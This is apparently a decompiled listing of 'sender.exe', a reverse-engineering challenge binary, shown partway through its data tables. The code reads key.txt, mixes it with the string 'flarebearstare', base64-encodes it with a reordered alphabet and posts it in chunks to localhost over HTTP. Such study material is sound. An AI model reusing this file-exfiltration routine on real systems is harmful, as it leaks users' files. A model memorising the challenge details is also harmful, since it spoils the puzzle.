  {104, 0, 105, 0, 45, 0, 105, 0, 110},
  {104, 0, 114, 0, 45, 0, 98, 0, 97},
  {104, 0, 114, 0, 45, 0, 104, 0, 114},
  {104, 0, 117, 0, 45, 0, 104, 0, 117},
  {104, 0, 121, 0, 45, 0, 97, 0, 109},
  {105, 0, 100, 0, 45, 0, 105, 0, 100},
  {105, 0, 115, 0, 45, 0, 105, 0, 115},
  {105, 0, 116, 0, 45, 0, 99, 0, 104},
  {105, 0, 116, 0, 45, 0, 105, 0, 116},
  {106, 0, 97, 0, 45, 0, 106, 0, 112},
  {107, 0, 97, 0, 45, 0, 103, 0, 101},
  {107, 0, 107, 0, 45, 0, 107, 0, 122},
  {107, 0, 110, 0, 45, 0, 105, 0, 110},
  {107, 0, 111, 0, 107, 0, 45, 0, 105, 0, 110},
  {107, 0, 111, 0, 45, 0, 107, 0, 114},
  {107, 0, 121, 0, 45, 0, 107, 0, 103},
  {108, 0, 116, 0, 45, 0, 108, 0, 116},
  {108, 0, 118, 0, 45, 0, 108, 0, 118},
  {109, 0, 105, 0, 45, 0, 110, 0, 122},
  {109, 0, 107, 0, 45, 0, 109, 0, 107},
  {109, 0, 108, 0, 45, 0, 105, 0, 110},
  {109, 0, 110, 0, 45, 0, 109, 0, 110},
  {109, 0, 114, 0, 45, 0, 105, 0, 110},
  {109, 0, 115, 0, 45, 0, 98, 0, 110},
  {109, 0, 115, 0, 45, 0, 109, 0, 121},
  {109, 0, 116, 0, 45, 0, 109, 0, 116},
  {110, 0, 98, 0, 45, 0, 110, 0, 111},
  {110, 0, 108, 0, 45, 0, 98, 0, 101},
  {110, 0, 108, 0, 45, 0, 110, 0, 108},
  {110, 0, 110, 0, 45, 0, 110, 0, 111},
  {110, 0, 115, 0, 45, 0, 122, 0, 97},
  {112, 0, 97, 0, 45, 0, 105, 0, 110},
  {112, 0, 108, 0, 45, 0, 112, 0, 108},
  {112, 0, 116, 0, 45, 0, 98, 0, 114},
  {112, 0, 116, 0, 45, 0, 112, 0, 116},
  {113, 0, 117, 0, 122, 0, 45, 0, 98, 0, 111},
  {113, 0, 117, 0, 122, 0, 45, 0, 101, 0, 99},
  {113, 0, 117, 0, 122, 0, 45, 0, 112, 0, 101},
  {114, 0, 111, 0, 45, 0, 114, 0, 111},
  {114, 0, 117, 0, 45, 0, 114, 0, 117},
  {115, 0, 97, 0, 45, 0, 105, 0, 110},
  {115, 0, 101, 0, 45, 0, 102, 0, 105},
  {115, 0, 101, 0, 45, 0, 110, 0, 111},
  {115, 0, 101, 0, 45, 0, 115, 0, 101},
  {115, 0, 107, 0, 45, 0, 115, 0, 107},
  {115, 0, 108, 0, 45, 0, 115, 0, 105},
  {115, 0, 109, 0, 97, 0, 45, 0, 110, 0, 111},
  {115, 0, 109, 0, 97, 0, 45, 0, 115, 0, 101},
  {115, 0, 109, 0, 106, 0, 45, 0, 110, 0, 111},
  {115, 0, 109, 0, 106, 0, 45, 0, 115, 0, 101},
  {115, 0, 109, 0, 110, 0, 45, 0, 102, 0, 105},
  {115, 0, 109, 0, 115, 0, 45, 0, 102, 0, 105},
  {115, 0, 113, 0, 45, 0, 97, 0, 108},
  {115, 0, 114, 0, 45, 0, 98, 0, 97, 0, 45, 0, 99, 0, 121, 0, 114, 0, 108},
  {115, 0, 114, 0, 45, 0, 98, 0, 97, 0, 45, 0, 108, 0, 97, 0, 116, 0, 110},
  {115, 0, 114, 0, 45, 0, 115, 0, 112, 0, 45, 0, 99, 0, 121, 0, 114, 0, 108},
  {115, 0, 114, 0, 45, 0, 115, 0, 112, 0, 45, 0, 108, 0, 97, 0, 116, 0, 110},
  {115, 0, 118, 0, 45, 0, 102, 0, 105},
  {115, 0, 118, 0, 45, 0, 115, 0, 101},
  {115, 0, 119, 0, 45, 0, 107, 0, 101},
  {115, 0, 121, 0, 114, 0, 45, 0, 115, 0, 121},
  {116, 0, 97, 0, 45, 0, 105, 0, 110},
  {116, 0, 101, 0, 45, 0, 105, 0, 110},
  {116, 0, 104, 0, 45, 0, 116, 0, 104},
  {116, 0, 110, 0, 45, 0, 122, 0, 97},
  {116, 0, 114, 0, 45, 0, 116, 0, 114},
  {116, 0, 116, 0, 45, 0, 114, 0, 117},
  {117, 0, 107, 0, 45, 0, 117, 0, 97},
  {117, 0, 114, 0, 45, 0, 112, 0, 107},
  {117, 0, 122, 0, 45, 0, 117, 0, 122, 0, 45, 0, 99, 0, 121, 0, 114, 0, 108},
  {117, 0, 122, 0, 45, 0, 117, 0, 122, 0, 45, 0, 108, 0, 97, 0, 116, 0, 110},
  {118, 0, 105, 0, 45, 0, 118, 0, 110},
  {120, 0, 104, 0, 45, 0, 122, 0, 97},
  {122, 0, 104, 0, 45, 0, 99, 0, 104, 0, 115},
  {122, 0, 104, 0, 45, 0, 99, 0, 104, 0, 116},
  {122, 0, 104, 0, 45, 0, 99, 0, 110},
  {122, 0, 104, 0, 45, 0, 104, 0, 107},
  {122, 0, 104, 0, 45, 0, 109, 0, 111},
  {122, 0, 104, 0, 45, 0, 115, 0, 103},
  {122, 0, 104, 0, 45, 0, 116, 0, 119},
  {122, 0, 117, 0, 45, 0, 122, 0, 97, 0, 0, 0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 
  27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40, 41, 42, 43, 44, 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59, 60, 61, 
  62, 63, 64, 65, 66, 67, 68, 69, 70, 71, 72, 73, 74, 75, 76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 86, 87, 88, 89, 90, 91, 92, 93, 94, 95, 96, 
  97, 98, 99, 100, 101, 102, 103, 104, 105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 123, 124, 125, 
  126, 127, 0, 67, 0, 79, 0, 78, 0, 79, 0, 85, 0, 84, 0, 36, 0, 0, 0, 65, 0, 0, 0, 23},
  {(void *)sub_4089d4},
  "e+000\000"
  "\000"
  "\000"
  "1#SNAN\000"
  "\000"
  "1#IND\000"
  "\000"
  "\000"
  "1#INF\000"
  "\000"
  "\000"
  "1#QNAN\000"
  "\000"
  "Mozilla/5.0 (Windows NT 6.1; WOW64) KEY\000"
  "[!] Could not open internet session.\n\000"
  "\000"
  "\000"
  "localhost\000"
  "\000"
  "\000"
  "[!] Could not connect to server: %s\n",
  "/\000"
  "\000"
  "\000"
  "POST\000"
  "\000"
  "\000"
  "\000"
  "[!] Could not open internet request.\n\000"
  "\000"
  "\000"
  "[!] Error sending key data.\n\000"
  "\000"
  "\000"
  "\000"
  "key.txt\000"
  "[!] Could not open key file: %s\n\000"
  "\000"
  "\000"
  "\000"
  "flarebearstare\000"
  "\000"
  "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/\000"
  "\000"
  "\000"
  "\000"
  "\000"
  "\000"
  "\000"
  "\000"
  "H",
  {(void *)&unk_412000, "0*"},
  {3},
};
__declspec(align(16)) struct data_412000 data_412000 = {
  {0xbb40e64e, 0x44bf19b1, 1, 22, 2, 2, 3, 2, 4, 24, 5, 13, 6, 9, 7, 12, 8, 12, 9, 12, 10, 7, 11, 8, 12, 22, 13, 22, 15, 2, 16, 13, 17, 18, 18, 
  2, 33, 13, 53, 2, 65, 13, 67, 2, 80, 17, 82, 13, 83, 13, 87, 22, 89, 11, 108, 13, 109, 32, 112, 28, 114, 9, 6, 22, 128, 10, 129, 10, 130, 9, 
  131, 22, 132, 13, 145, 41, 158, 13, 161, 2, 164, 11, 167, 13, 183, 17, 206, 2, 215, 11, 1816, 12, 12, 8},
  {(void *)&byte_413f40, 0, (void *)&byte_413f40, (void *)0x101ULL, 0, 0, (void *)0x1000ULL, 0, 0, 0, 0, (void *)0x2ULL, (void *)0x1ULL, 0, 0, 0, 
  0, 0, 0, (void *)0x2ULL, (void *)0x2ULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, "(null)", (void *)&byte_40d168, (void *)0xffffffffULL, 0, (void *)0xffffffffULL, (void *)0xa80ULL, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, (void *)0xffffffffULL, 0, 0, (void *)0x1ULL, 0, (void *)0x1ULL, 0, 0, 0, (void *)0x1ULL, 0, 
  (void *)0x1ULL, 0, 0, 0, (void *)0x1ULL, 0, (void *)0x1ULL, 0, (void *)0x1ULL, 0, 0, 0, (void *)0x1ULL, 0, 0, 0, (void *)0x1ULL, 0, 
  (void *)0x1ULL, 0, (void *)0x1ULL, 0, 0, 0, (void *)0x1ULL, 0, (void *)0x1ULL, 0, (void *)0x1ULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, (void *)0x10100000ULL, 
  (void *)0x10101010ULL, (void *)0x10101010ULL, (void *)0x10101010ULL, (void *)0x10101010ULL, (void *)0x10101010ULL, (void *)0x10101010ULL, 0, 
  (void *)0x20200000ULL, (void *)0x20202020ULL, (void *)0x20202020ULL, (void *)0x20202020ULL, (void *)0x20202020ULL, (void *)0x20202020ULL, 
  (void *)0x20202020ULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, (void *)0x63626100ULL, (void *)0x67666564ULL, (void *)0x6b6a6968ULL, (void *)0x6f6e6d6cULL, 
  (void *)0x73727170ULL, (void *)0x77767574ULL, (void *)0x7a7978ULL, 0, (void *)0x43424100ULL, (void *)0x47464544ULL, (void *)0x4b4a4948ULL, 
  (void *)0x4f4e4d4cULL, (void *)0x53525150ULL, (void *)0x57565554ULL, (void *)0x5a5958ULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, (void *)0x10100000ULL, 
  (void *)0x10101010ULL, (void *)0x10101010ULL, (void *)0x10101010ULL, (void *)0x10101010ULL, (void *)0x10101010ULL, (void *)0x10101010ULL, 0, 
  (void *)0x20200000ULL, (void *)0x20202020ULL, (void *)0x20202020ULL, (void *)0x20202020ULL, (void *)0x20202020ULL, (void *)0x20202020ULL, 
  (void *)0x20202020ULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, (void *)0x62610000ULL, (void *)0x66656463ULL, (void *)0x6a696867ULL, (void *)0x6e6d6c6bULL, 
  (void *)0x7271706fULL, (void *)0x76757473ULL, (void *)0x7a797877ULL, 0, (void *)0x42410000ULL, (void *)0x46454443ULL, (void *)0x4a494847ULL, 
  (void *)0x4e4d4c4bULL, (void *)0x5251504fULL, (void *)0x56555453ULL, (void *)0x5a595857ULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, (void *)0x8040201ULL, (char *)&unk_412000 + 1912, (void *)0x3a4ULL, 
  (void *)0x82798260ULL, (void *)0x21ULL, 0, (void *)0xdfa6ULL, 0, (void *)0xa5a1ULL, 0, (void *)0xfce09f81ULL, 0, (void *)0xfc807e40ULL, 0, 
  (void *)0x3a8ULL, (void *)0xa3daa3c1ULL, (void *)0x20ULL, 0, 0, 0, 0, 0, (void *)0xfe81ULL, 0, (void *)0xfe40ULL, 0, (void *)0x3b5ULL, 
  (void *)0xa3daa3c1ULL, (void *)0x20ULL, 0, 0, 0, 0, 0, (void *)0xfe81ULL, 0, (void *)0xfe41ULL, 0, (void *)0x3b6ULL, (void *)0xa2e4a2cfULL, 
  (void *)0xa2e5001aULL, (void *)0x5ba2e8ULL, 0, 0, 0, 0, (void *)0xfe81ULL, 0, (void *)0xfea17e40ULL, 0, (void *)0x551ULL, 
  (void *)0xda5eda51ULL, (void *)0xda5f0020ULL, (void *)0x32da6aULL, 0, 0, 0, 0, (void *)0xded8d381ULL, (void *)0xf9e0ULL, 
  (void *)0xfe817e31ULL, 0, (void *)0x1ULL, (void *)0x43ULL, "Sun", "Mon", "Tue", "Wed", "Thu", "Fri", "Sat", "Sunday", "Monday", "Tuesday", 
  "Wednesday", "Thursday", "Friday", "Saturday", "Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec", "January", 
  "February", "March", "April", "May", "June", "July", "August", "September", "October", "November", "December", "AM", "PM", "MM/dd/yy", 
  "dddd, MMMM dd, yyyy", "HH:mm:ss", (void *)0x1ULL, 0, (void *)&byte_40e1b0, (void *)&byte_40e1b8, (void *)&byte_40e1c0, (void *)&byte_40e1c8, 
  (void *)&byte_40e1d0, (void *)&byte_40e1d8, (void *)&byte_40e1e0, (void *)&byte_40e1e8, (void *)&byte_40e1f8, (void *)&byte_40e208, 
  (void *)&byte_40e218, (void *)&byte_40e22c, (void *)&byte_40e240, (void *)&byte_40e250, (void *)&byte_40e264, (void *)&byte_40e26c, 
  (void *)&byte_40e274, (void *)&byte_40e27c, (void *)&byte_40e284, (void *)&byte_40e28c, (void *)&byte_40e294, (void *)&byte_40e29c, 
  (void *)&byte_40e2a4, (void *)&byte_40e2ac, (void *)&byte_40e2b4, (void *)&byte_40e2bc, (void *)&byte_40e2c4, (void *)&byte_40e2d4, 
  (void *)&byte_40e2e8, (void *)&byte_40e2f4, (void *)&byte_40e284, (void *)&byte_40e300, (void *)&byte_40e30c, (void *)&byte_40e318, 
  (void *)&byte_40e328, (void *)&byte_40e33c, (void *)&byte_40e34c, (void *)&byte_40e360, (void *)&byte_40e374, (void *)&byte_40e37c, 
  (void *)&byte_40e384, (void *)&byte_40e398, (void *)&byte_40e3c0, (void *)&byte_40e3d4, (void *)&byte_412c00},
  {1},
  {(char *)&unk_412000 + 2708, 0, 0, 0, (char *)&unk_412000 + 2708, 0, 0, 0, (char *)&unk_412000 + 2708, 0, 0, 0, (char *)&unk_412000 + 2708, 0, 
  0, 0, (char *)&unk_412000 + 2708, 0, 0, (void *)0x1ULL, (void *)0x1ULL, 0, 0, 0, (void *)&off_412d00, 0, 0, (void *)&byte_40e560, 
  (void *)&byte_40e9e8, (void *)&byte_40eb68, (char *)&unk_412000 + 2712, 0, 0, 0, 0, 0, 0, (void *)0xfffffffeULL, (void *)sub_4078ef, 
  (void *)sub_4078ef, (void *)sub_4078ef, (void *)sub_4078ef, (void *)sub_4078ef, (void *)sub_4078ef, (void *)sub_4078ef, (void *)sub_4078ef, 
  (void *)sub_4078ef, (void *)sub_4078ef, 0, 0, 0, (void *)0x1ULL, 0, (void *)&off_412d00, (void *)0x2eULL},
  {(char *)&byte_412c00 + 252, (void *)&byte_413e4c, (void *)&byte_413e4c, (void *)&byte_413e4c, (void *)&byte_413e4c, (void *)&byte_413e4c, 
  (void *)&byte_413e4c, (void *)&byte_413e4c, (void *)&byte_413e4c, (void *)&byte_413e4c},
  {127, 127, 127, 127, 127, 127, 127, 127},
  {(void *)&byte_412d50, (void *)&byte_413e50, (void *)&byte_413e50, (void *)&byte_413e50, (void *)&byte_413e50, (void *)&byte_413e50, 
  (void *)&byte_413e50, (void *)&byte_413e50},
  {46},
  {(void *)&byte_40e560, (void *)&byte_40e762, 0, (void *)0x19930520ULL, 0, 0, 0, (void *)0x2ULL, 0, 0, 0, (void *)&byte_40e764, 0, 0, 0, 
  (void *)0xfffffffeULL, 0, 0, 0, (void *)0x9875ULL, (void *)0x9873ULL, 0, 0, 0, (void *)0x7ff00000ULL, (void *)0x400ULL, 
  (void *)0xfffffc01ULL, (void *)0x35ULL, (void *)0xbULL, (void *)0x40ULL, (void *)0x3ffULL, (void *)0x80ULL, (void *)0xffffff81ULL, 
  (void *)0x18ULL, (void *)0x8ULL, (void *)0x20ULL, (void *)0x7fULL, 0, 0, (void *)0x4002a000ULL, 0, 0, (void *)0x4005c800ULL, 0, 0, 
  (void *)0x4008fa00ULL, 0, 0, (void *)0x400c9c40ULL, 0, 0, (void *)0x400fc350ULL, 0, 0, (void *)0x4012f424ULL, 0, (void *)0x80000000ULL, 
  (void *)0x40169896ULL, 0, (void *)0x20000000ULL, (void *)0x4019bebcULL, 0, (void *)0xc9bf0400ULL, (void *)0x40348e1bULL, 
  (void *)0xa1000000ULL, (void *)0x1bceccedULL, (void *)0x404ed3c2ULL, (void *)0xb59ef020ULL, (void *)0xada82b70ULL, (void *)0x40699dc5ULL, 
  (void *)0x25fd5dd0ULL, (void *)0x4f8e1ae5ULL, (void *)0x4083eb19ULL, (void *)0x95d79671ULL, (void *)0x8d050e43ULL, (void *)0x409eaf29ULL, 
  (void *)0x44a0bff9ULL, (void *)0x8f1281edULL, (void *)0x40b98281ULL, (void *)0xa6d53cbfULL, (void *)0x1f49ffcfULL, (void *)0x40d3c278ULL, 
  (void *)0x8ce0c66fULL, (void *)0x47c980e9ULL, (void *)0x41a893baULL, (void *)0x556b85bcULL, (void *)0xf78d3927ULL, (void *)0x427ce070ULL, 
  (void *)0xde8eddbcULL, (void *)0xebfb9df9ULL, (void *)0x4351aa7eULL, (void *)0xe376e6a1ULL, (void *)0x2f29f2ccULL, (void *)0x44268184ULL, 
  (void *)0xaa171028ULL, (void *)0xe310aef8ULL, (void *)0x44fac4c5ULL, (void *)0xf3d4a7ebULL, (void *)0x4ae1ebf7ULL, (void *)0x45cf957aULL, 
  (void *)0x91c7cc65ULL, (void *)0xa0aea60eULL, (void *)0x46a3e319ULL, (void *)0xc17650dULL, (void *)0x75868175ULL, (void *)0x4d48c976ULL, 
  (void *)0xa7e44258ULL, (void *)0x353b3993ULL, (void *)0x53edb2b8ULL, (void *)0x5de5a74dULL, (void *)0x3b5dc53dULL, (void *)0x5a929e8bULL, 
  (void *)0xf0a65dffULL, (void *)0x54c020a1ULL, (void *)0x61378ca5ULL, (void *)0x5a8bfdd1ULL, (void *)0x5d25d88bULL, (void *)0x67dbf989ULL, 
  (void *)0xf3f895aaULL, (void *)0xc8a2bf27ULL, (void *)0x6e80dd5dULL, (void *)0x979bc94cULL, (void *)0x52028a20ULL, (void *)0x7525c460ULL, 0, 
  (void *)0xcccdcccdULL, (void *)0xccccccccULL, (void *)0x3ffbccccULL, (void *)0xd70a3d71ULL, (void *)0xa3d70a3ULL, (void *)0x3ff8a3d7ULL, 
  (void *)0xdf3b645aULL, (void *)0x6e978d4fULL, (void *)0x3ff58312ULL, (void *)0x652cd3c3ULL, (void *)0x1758e219ULL, (void *)0x3ff1d1b7ULL, 
  (void *)0x84230fd0ULL, (void *)0xac471b47ULL, (void *)0x3feea7c5ULL, (void *)0x69b6a640ULL, (void *)0xbd05af6cULL, (void *)0x3feb8637ULL, 
  (void *)0x42bc3d33ULL, (void *)0x94d5e57aULL, (void *)0x3fe7d6bfULL, (void *)0xcefdfdc2ULL, (void *)0x77118461ULL, (void *)0x3fe4abccULL, 
  (void *)0xe15b4c2fULL, (void *)0x94bec44dULL, (void *)0x3fc9e695ULL, (void *)0x3b53c492ULL, (void *)0x14cd4475ULL, (void *)0x3faf9abeULL, 
  (void *)0x94ba67deULL, (void *)0x1ead4539ULL, (void *)0x3f94cfb1ULL, (void *)0xe2c62324ULL, (void *)0x313bbabcULL, (void *)0x3f7a8b61ULL, 
  (void *)0xc1595561ULL, (void *)0x7c53b17eULL, (void *)0x3f5fbb12ULL, (void *)0x8d2feed7ULL, (void *)0x8592be06ULL, (void *)0x3f44fb15ULL, 
  (void *)0xe9a53f24ULL, (void *)0xea27a539ULL, (void *)0x3f2aa87fULL, (void *)0xe4a1ac7dULL, (void *)0x467c64bcULL, (void *)0x3e55ddd0ULL, 
  (void *)0xcc067b63ULL, (void *)0x83775423ULL, (void *)0x3d8191ffULL, (void *)0x193afa91ULL, (void *)0x4325637aULL, (void *)0x3cacc031ULL, 
  (void *)0x38d18921ULL, (void *)0xb8974782ULL, (void *)0x3bd7fd00ULL, (void *)0x85888dcULL, (void *)0xe3e8b11bULL, (void *)0x3b03a686ULL, 
  (void *)0x424584c6ULL, (void *)0x7599b607ULL, (void *)0x3a2edb37ULL, (void *)0xd21c7133ULL, (void *)0xee32db23ULL, (void *)0x395a9049ULL, 
  (void *)0xc0be87a6ULL, (void *)0x82a5da57ULL, (void *)0x32b5a2a6ULL, (void *)0x11b268e2ULL, (void *)0x449f52a7ULL, (void *)0x2c10b759ULL, 
  (void *)0x2de44925ULL, (void *)0x534f3436ULL, (void *)0x256bceaeULL, (void *)0xa404598fULL, (void *)0x7dc2dec0ULL, (void *)0x1ec6e8fbULL, 
  (void *)0x5a88e79eULL, (void *)0xbf3c9157ULL, (void *)0x18228350ULL, (void *)0x62654b4eULL, (void *)0xaf8f83fdULL, (void *)0x117d9406ULL, 
  (void *)0x9fde2de4ULL, (void *)0x4c8d2ceULL, (void *)0xad8a6ddULL, 0, 0, 0, 0, (void *)0x80000000ULL, (void *)0x4410ULL, (void *)0x1ULL, 
  (void *)0x80000000ULL, (void *)0x3000ULL, (void *)0x1ULL},
};
struct data_413e4c data_413e4c;
#pragma pack(pop)


int __cdecl sub_401100(void)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  int v5;
  int v6;
  unsigned int v7;
  int v8;
  int var_8000C;
  _BYTE var_80008 [524288];

  var_8000C = 0;
  v1 = CreateFileA("key.txt",-0x80000000, 0, 0, 3, 128, 0);
  if (v1 != -1) {
    // never ran
    ReadFile(v1, var_80008, 524288,&var_8000C, 0);
    CloseHandle(v1);
    v2 = (unsigned int)var_8000C;
    if (v2 == 0) {
      return 1;
    }
    sub_401250(var_80008, v2);
    if (v2 % 3 == 0) {
      v3 = 0;
    }
    else {
      v3 = v2 / 3 * 3 - v2 + 3;
    }
    v4 = (v3 + v2) / 3 << 2;
    v5 = calloc(1, v4 + 1);
    v6 = sub_4012a0(var_80008, v2, v5, v4);
    if (v6 == 0) {
      return 0;
    }
    for (v7 = 0; v7 < v4; v7 += 4) {
      v8 = sub_401000(v7 + v5);
      if (v8 == 0) {
        return 0;
      }
    }
    return 1;
  }
  printf("[!] Could not open key file: %s\n");
  return 0;
}


int __cdecl main(void)
{

  sub_401100();
  return 0;
}

// 0x16a6 not written: a function that opens the stack and does not come back after its call


int __fastcall sub_401000(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;

  v1 = InternetOpenA("Mozilla/5.0 (Windows NT 6.1; WOW64) KEY", 0, 0, 0, 0);
  if (v1 != 0) {
    // never ran
    v2 = InternetConnectA(v1,"localhost", 80, 0, 0, 3, 0, 1);
    if (v2 != 0) {
      v3 = HttpOpenRequestA(v2,"POST",&byte_410e28, 0, 0, 0, 0, 1);
      if (v3 != 0) {
        v4 = HttpSendRequestA(v3, 0, 0, a1, 4);
        if (v4 != 0) {
          InternetCloseHandle(v3);
          InternetCloseHandle(v2);
          InternetCloseHandle(v1);
          return 1;
        }
        printf("[!] Error sending key data.\n");
        InternetCloseHandle(v3);
        InternetCloseHandle(v2);
        InternetCloseHandle(v1);
        return 0;
      }
      printf("[!] Could not open internet request.\n");
      return 0;
    }
    printf("[!] Could not connect to server: %s\n");
    return 0;
  }
  printf("[!] Could not open internet session.\n");
  return 0;
}


void __fastcall sub_401250(int a1, unsigned int a2)
{
  unsigned int v1;

  for (v1 = 0; v1 < a2; v1++) {
    // never ran
    *(_BYTE *)(v1 + a1) += *(_BYTE *)(v1 % 14 + (int)"flarebearstare");
  }
  return;
}


int __cdecl sub_4012a0(int a1, unsigned int a2, int a3, unsigned int a4)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  unsigned int v5;
  int v6;
  _BYTE var_4C [68];

  *(_BYTE *)((int)var_4C + 0x40) = 0;
  memcpy((char *)(int)var_4C,"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUV", 48);
  v1 = (int)(a2 % 3);
  memcpy((char *)((int)var_4C + 0x30),"WXYZ0123456789+/", 16);
  if (a2 == 0) {
    // never ran
    v2 = 0;
  }
  else {
    // never ran
    v3 = 1;
    v2 = 0;
    while (v3 - 1 < a2) {
      v4 = (unsigned int)*(_BYTE *)(a1 + v3 - 1) << 16;
      if (a2 > v3) {
        v4 += (unsigned int)*(_BYTE *)(v3 + a1) << 8;
      }
      if (a2 > v3 + 1) {
        v4 += (unsigned int)*(_BYTE *)(v3 + a1 + 1);
      }
      if (a4 <= v2) {
        return 1;
      }
      *(_BYTE *)(a3 + v2) = *(_BYTE *)((int)var_4C + (v4 >> 18 & 0x3f));
      if (a4 <= v2 + 1) {
        return 1;
      }
      *(_BYTE *)(a3 + v2 + 1) = *(_BYTE *)((int)var_4C + (v4 >> 12 & 0x3f));
      v5 = v2 + 2;
      if (a2 > v3) {
        if (a4 <= v5) {
          return 1;
        }
        *(_BYTE *)(a3 + v2 + 2) = *(_BYTE *)((int)var_4C + (v4 >> 6 & 0x3f));
        v5 = v2 + 3;
      }
      if (a2 <= v3 + 1) {
        v2 = v5;
      }
      else {
        if (a4 <= v5) {
          return 1;
        }
        *(_BYTE *)(a3 + v5) = *(_BYTE *)((int)var_4C + (unsigned int)(unsigned __int8)(v4 & 0x3f));
        v2 = v5 + 1;
      }
      v3 += 3;
    }
  }
  v6 = v1 - 1;
  if (v6 == 0 || v6 == 1) {
    // never ran
    do {
      if (a4 <= v2) {
        return 1;
      }
      *(_BYTE *)(a3 + v2) = '=';
      v1++;
      v2++;
    } while (v1 < 3);
  }
  if (a4 <= v2) {
    // never ran
    return 1;
  }
  *(_BYTE *)(a3 + v2) = 0;
  return 0;
}


__int64 __cdecl sub_407a34(int a1)
{

  return (*(code *)a1)();
}

// machine code of sender.exe, besides 174 functions of libraries: 6 written of 39
//   not written: sub_16a6: a function that opens the stack and does not come back after its call
//   not written: sub_c4e8 (IsProcessorFeaturePresent): only jumps to the import IsProcessorFeaturePresent
//   not written: code at +0x1a82 to +0x1a96: it ran, and no function that is listed here reaches it
//   not written: code at +0x1a9c to +0x1ab4: it ran, and no function that is listed here reaches it
//   not written: code at +0x1ad2 to +0x1b03: it ran, and no function that is listed here reaches it
//   not written: code at +0x1b08 to +0x1b1c: it ran, and no function that is listed here reaches it
//   not written: code at +0x1ef0 to +0x1f24: it ran, and no function that is listed here reaches it
//   not written: code at +0x20e8 to +0x2106: it ran, and no function that is listed here reaches it
//   not written: code at +0x213e to +0x216a: it ran, and no function that is listed here reaches it
//   not written: code at +0x220b to +0x221b: it ran, and no function that is listed here reaches it
//   not written: code at +0x221d to +0x2234: it ran, and no function that is listed here reaches it
//   not written: code at +0x2337 to +0x2340: it ran, and no function that is listed here reaches it
//   not written: code at +0x2523 to +0x252c: it ran, and no function that is listed here reaches it
//   not written: code at +0x2687 to +0x268b: it ran, and no function that is listed here reaches it
//   not written: code at +0x2691 to +0x26ba: it ran, and no function that is listed here reaches it
//   not written: code at +0x26ef to +0x274e: it ran, and no function that is listed here reaches it
//   not written: code at +0x276b to +0x277a: it ran, and no function that is listed here reaches it
//   not written: code at +0x27f7 to +0x2823: it ran, and no function that is listed here reaches it
//   not written: code at +0x2841 to +0x284b: it ran, and no function that is listed here reaches it
//   not written: code at +0x285a to +0x2860: it ran, and no function that is listed here reaches it
//   not written: code at +0x2c05 to +0x2c13: it ran, and no function that is listed here reaches it
//   not written: code at +0x3c6f to +0x3c7d: it ran, and no function that is listed here reaches it
//   not written: code at +0x3c88 to +0x3c8f: it ran, and no function that is listed here reaches it
//   not written: code at +0x5857 to +0x587a: it ran, and no function that is listed here reaches it
//   not written: code at +0x587f to +0x5886: it ran, and no function that is listed here reaches it
//   not written: code at +0x60e1 to +0x6176: it ran, and no function that is listed here reaches it
//   not written: code at +0x61b9 to +0x61fa: it ran, and no function that is listed here reaches it
//   not written: code at +0x61fc to +0x625a: it ran, and no function that is listed here reaches it
//   not written: code at +0x879c to +0x87b5: it ran, and no function that is listed here reaches it
//   not written: code at +0x87df to +0x87e5: it ran, and no function that is listed here reaches it
//   not written: code at +0x881c to +0x882b: it ran, and no function that is listed here reaches it
//   not written: code at +0x8832 to +0x8833: it ran, and no function that is listed here reaches it
